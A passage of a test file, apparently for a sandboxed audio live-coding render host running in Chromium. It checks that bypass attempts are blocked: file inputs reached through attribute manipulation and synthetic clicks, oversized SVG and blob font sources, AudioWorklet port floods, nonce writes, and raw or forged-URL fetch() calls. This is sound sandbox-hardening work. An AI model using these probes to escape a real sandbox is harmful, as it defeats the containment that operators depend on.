        if (navigator.install !== undefined) fail('NAV_INSTALL_ALIVE');
        const navInstDesc = Object.getOwnPropertyDescriptor(Navigator.prototype, 'install');
        if (navInstDesc && navInstDesc.configurable !== false) fail('NAV_INSTALL_CONFIGURABLE');
        for (const gName of [
          'HTMLInstallElement',
          'InstallResultEvent',
          'BeforeInstallPromptEvent',
          'HTMLCameraElement',
          'HTMLMicrophoneElement',
          'HTMLGeolocationElement',
          'HTMLUserMediaElement',
          'HTMLPermissionElement',
          'LaunchParams',
        ]) {
          if (globalThis[gName] !== undefined) fail('GLOBAL_' + gName);
        }

        // CSSFontFaceRule.style.src must enforce assertSafeCssDataImages while allowing benign local().
        const ffSheet89 = new CSSStyleSheet();
        ffSheet89.replaceSync('@font-face { font-family: p89; }');
        const ffRule89 = ffSheet89.cssRules[0];
        ffRule89.style.src = 'local(' + q + 'Arial' + q + ')';
        if (!ffRule89.style.src.includes('Arial')) fail('FF_SRC_BENIGN');
        let ffSvgBlocked = false;
        try {
          ffRule89.style.src = 'url(' + q + 'data:image/svg+xml,<svg width=99999999></svg>' + q + ')';
        } catch {
          ffSvgBlocked = true;
        }
        if (!ffSvgBlocked) fail('FF_SRC_SVG');
        let ffBlobBlocked = false;
        try {
          ffRule89.style.src = 'url(' + q + 'blob:https://example.invalid/p89#frag' + q + ')';
        } catch {
          ffBlobBlocked = true;
        }
        if (!ffBlobBlocked) fail('FF_SRC_BLOB');

        // HTMLInputElement / HTMLSelectElement showPicker(), <input type="file"> via all attr sinks,
        // and <input>/<label> .click() activation must be blocked.
        const inp89 = document.createElement('input');
        const sel89 = document.createElement('select');
        const lbl89 = document.createElement('label');
        const span89 = document.createElement('span');
        lbl89.appendChild(inp89);
        lbl89.appendChild(span89);
        for (const [label, fn] of [
          ['INPUT_SHOW_PICKER', () => inp89.showPicker()],
          ['SELECT_SHOW_PICKER', () => sel89.showPicker()],
          ['INPUT_TYPE_PROP', () => { inp89.type = 'file'; }],
          ['INPUT_TYPE_PROP_WS', () => { inp89.type = ' FILE '; }],
          ['INPUT_SET_ATTR', () => inp89.setAttribute('type', 'file')],
          ['INPUT_SET_ATTR_NS', () => inp89.setAttributeNS(null, 'type', 'file')],
          ['INPUT_SET_ATTR_NODE', () => { const a = document.createAttribute('type'); a.value = 'file'; inp89.setAttributeNode(a); }],
          ['INPUT_SET_NAMED_ITEM', () => { const a = document.createAttribute('type'); a.value = 'file'; inp89.attributes.setNamedItem(a); }],
          ['INPUT_ATTR_MUTATE', () => { inp89.setAttribute('type', 'text'); const a = inp89.getAttributeNode('type'); a.value = 'file'; }],
          ['INPUT_CLICK', () => inp89.click()],
          ['LABEL_CLICK', () => lbl89.click()],
          ['SPAN_IN_LABEL_CLICK', () => span89.click()],
        ]) {
          let blocked = false;
          try { fn(); } catch { blocked = true; }
          if (!blocked) fail(label);
        }
        // Unrelated element click() remains allowed.
        const div89 = document.createElement('div');
        div89.click();

        // Pass 90: synthetic EventTarget.prototype.dispatchEvent("click"/"DOMActivate") on <input>/<label>/descendants
        // must also be blocked, alongside ariaNotify, attachShadow, getGamepads/Gamepad/TimelineTrigger, and CSSFunctionDescriptors.result.
        const colorInp90 = document.createElement('input');
        colorInp90.type = 'color';
        const lbl90 = document.createElement('label');
        const span90 = document.createElement('span');
        const txt90 = document.createTextNode('pick');
        span90.appendChild(txt90);
        lbl90.appendChild(colorInp90);
        lbl90.appendChild(span90);
        for (const [label, fn] of [
          ['INPUT_DISPATCH_MOUSE_CLICK', () => colorInp90.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true }))],
          ['INPUT_DISPATCH_POINTER_CLICK', () => colorInp90.dispatchEvent(new PointerEvent('click', { bubbles: true, cancelable: true }))],
          ['INPUT_DISPATCH_DOMACTIVATE', () => colorInp90.dispatchEvent(new Event('DOMActivate', { bubbles: true }))],
          ['LABEL_DISPATCH_CLICK', () => lbl90.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true }))],
          ['SPAN_IN_LABEL_DISPATCH_CLICK', () => span90.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true }))],
          ['TEXT_IN_LABEL_DISPATCH_CLICK', () => txt90.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true }))],
          ['ATTACH_SHADOW', () => div89.attachShadow({ mode: 'open' })],
        ]) {
          let blocked = false;
          try { fn(); } catch { blocked = true; }
          if (!blocked) fail(label);
        }
        if (typeof document.ariaNotify === 'function') {
          let blocked = false;
          try { document.ariaNotify('blocked'); } catch { blocked = true; }
          if (!blocked) fail('DOC_ARIA_NOTIFY');
        }
        if (typeof div89.ariaNotify === 'function') {
          let blocked = false;
          try { div89.ariaNotify('blocked'); } catch { blocked = true; }
          if (!blocked) fail('EL_ARIA_NOTIFY');
        }
        if (navigator.getGamepads !== undefined) fail('NAV_GET_GAMEPADS');
        if (navigator.modelContext !== undefined) fail('NAV_MODEL_CONTEXT');
        if (navigator.contacts !== undefined) fail('NAV_CONTACTS');
        for (const g of ['Gamepad', 'GamepadButton', 'GamepadHapticActuator', 'GamepadEvent', 'TimelineTrigger', 'TimelineTriggerRange', 'TimelineTriggerRangeList', 'ModelContext', 'ContactsManager']) {
          if (globalThis[g] !== undefined) fail('GLOBAL_' + g);
        }
        // Unrelated element dispatchEvent("click") and non-click dispatchEvent on input remain allowed.
        div89.dispatchEvent(new MouseEvent('click', { bubbles: true }));
        colorInp90.dispatchEvent(new Event('input'));
        // CSSFunctionDescriptors.prototype.result guard (Chromium 153+).
        if (typeof CSSFunctionDescriptors === 'function') {
          const resultDesc = Object.getOwnPropertyDescriptor(CSSFunctionDescriptors.prototype, 'result');
          if (!resultDesc || resultDesc.configurable !== false) fail('CSS_FN_RESULT_NOT_LOCKED');
        }

        // Pass 91: AudioWorklet.prototype.port and AudioWorkletGlobalScope.port must be closed/disabled
        // and non-processor MessagePort.postMessage inside AudioWorkletGlobalScope must enforce caps.
        if (oac88.audioWorklet.port !== undefined) fail('AW_PORT_ALIVE');
        const awPortDesc91 = Object.getOwnPropertyDescriptor(AudioWorklet.prototype, 'port');
        if (awPortDesc91 && awPortDesc91.configurable !== false) fail('AW_PORT_CONFIGURABLE');
        if (Object.isExtensible(AudioWorklet.prototype)) fail('AW_PROTO_EXTENSIBLE');
        const oac91 = new OfflineAudioContext(1, 128, 44100);
        const procSrc91 = [
          'const topPort = globalThis.port;',
          'const topPortDesc = Object.getOwnPropertyDescriptor(globalThis, ' + sq + 'port' + sq + ');',
          'const awgsProto91 = Object.getPrototypeOf(globalThis);',
          'const protoPortDesc = awgsProto91 ? Object.getOwnPropertyDescriptor(awgsProto91, ' + sq + 'port' + sq + ') : null;',
          'registerProcessor(' + sq + 'p91-probe' + sq + ', class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    let bigBlocked = false;',
          '    try { this.port.postMessage(' + sq + 'a' + sq + '.repeat(40000)); } catch { bigBlocked = true; }',
          '    this.port.postMessage({',
          '      topPortUndefined: topPort === undefined,',
          '      topPortLocked: !!topPortDesc && topPortDesc.configurable === false,',
          '      protoPortLocked: !protoPortDesc || protoPortDesc.configurable === false,',
          '      bigBlocked,',
          '    });',
          '  }',
          '  process() { return false; }',
          '});',
        ].join('\\n');
        const modUrl91 = URL.createObjectURL(new Blob([procSrc91], { type: 'text/javascript' }));
        await oac91.audioWorklet.addModule(modUrl91);
        const node91 = new AudioWorkletNode(oac91, 'p91-probe');
        const workletMsg91 = await new Promise((resolve, reject) => {
          const t = setTimeout(() => reject(new Error('P91_WORKLET_TIMEOUT')), 4000);
          node91.port.onmessage = (ev) => { clearTimeout(t); resolve(ev.data); };
          oac91.startRendering().catch(() => {});
        });
        URL.revokeObjectURL(modUrl91);
        if (!workletMsg91.topPortUndefined) fail('WORKLET_GLOBAL_PORT_ALIVE');
        if (!workletMsg91.topPortLocked) fail('WORKLET_GLOBAL_PORT_UNLOCKED');
        if (!workletMsg91.protoPortLocked) fail('WORKLET_PROTO_PORT_UNLOCKED');
        if (!workletMsg91.bigBlocked) fail('WORKLET_PORT_SIZE_UNBOUNDED');

        // Pass 93: HTMLElement.nonce, ARIAMixin element reflection (ariaActionsElements /
        // ariaControlsElements), and document.xmlStandalone/xmlVersion must be locked/inert.
        {
          let nonceBlocked = false;
          try { document.body.nonce = 'LEAK'; } catch { nonceBlocked = true; }
          if (!nonceBlocked || document.body.nonce !== '') fail('NONCE_NOT_BLOCKED');
          let xmlBlocked = false;
          try { document.xmlStandalone = true; } catch { xmlBlocked = true; }
          if (!xmlBlocked || document.xmlStandalone !== false) fail('XML_STANDALONE_NOT_BLOCKED');
          for (const ariaProp of ['ariaActionsElements', 'ariaControlsElements']) {
            if (ariaProp in Element.prototype) {
              let ariaBlocked = false;
              try { document.body[ariaProp] = [document.body]; } catch { ariaBlocked = true; }
              if (!ariaBlocked || document.body[ariaProp] !== null) fail('ARIA_EL_' + ariaProp);
            }
          }
        }

        // CLI render host disables XMLHttpRequest and blocks raw fetch() during both evaluate()
        // and queryArc(), even for URLs registered via samples().
        {
          if (typeof XMLHttpRequest !== 'undefined') fail('CLI_XHR_STILL_PRESENT');
          samples({ p97probe: 'https://cdn.example.test/kit/bd.wav' });
          let evalFetchBlocked = false;
          try {
            await fetch('https://cdn.example.test/kit/bd.wav');
          } catch (e) {
            evalFetchBlocked = /Direct fetch\\(\\) is disabled/i.test(String(e));
          }
          if (!evalFetchBlocked) fail('CLI_RAW_FETCH_IN_EVAL_NOT_BLOCKED');
          let forgedUrlBlocked = false;
          try {
            await fetch(Object.create(URL.prototype));
          } catch (e) {
            forgedUrlBlocked = /Direct fetch\\(\\) is disabled/i.test(String(e));
          }
          if (!forgedUrlBlocked) fail('CLI_FORGED_URL_FETCH_NOT_BLOCKED');
        }

        s('sine').withValue((v) => {
          fetch('https://cdn.example.test/kit/bd.wav').then(
            () => { throw new Error('CLI_RAW_FETCH_IN_QUERYARC_NOT_BLOCKED'); },
            () => {},
          );
          return v;
        })
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res8.ok, true, `Pass 88 live Chromium check failed: ${res8.error ?? ""}`);
  } finally {
    await host.close();
  }
});

